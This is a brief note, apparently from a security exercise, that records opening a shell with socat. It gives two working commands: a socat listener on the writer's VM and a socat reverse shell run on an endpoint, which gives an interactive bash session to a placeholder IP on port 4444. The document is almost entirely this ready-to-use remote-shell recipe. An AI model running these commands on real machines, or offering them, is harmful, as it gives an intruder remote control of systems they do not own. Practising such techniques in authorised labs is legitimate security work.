Attempted a shell using socat, a popular command line utility.

Ran the following on my VM

`socat file: \`tty\`,raw,echo=0 tcp-listen:4444`

Ran the following on our endpoint

`socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:INSERT_IP_HERE:4444`

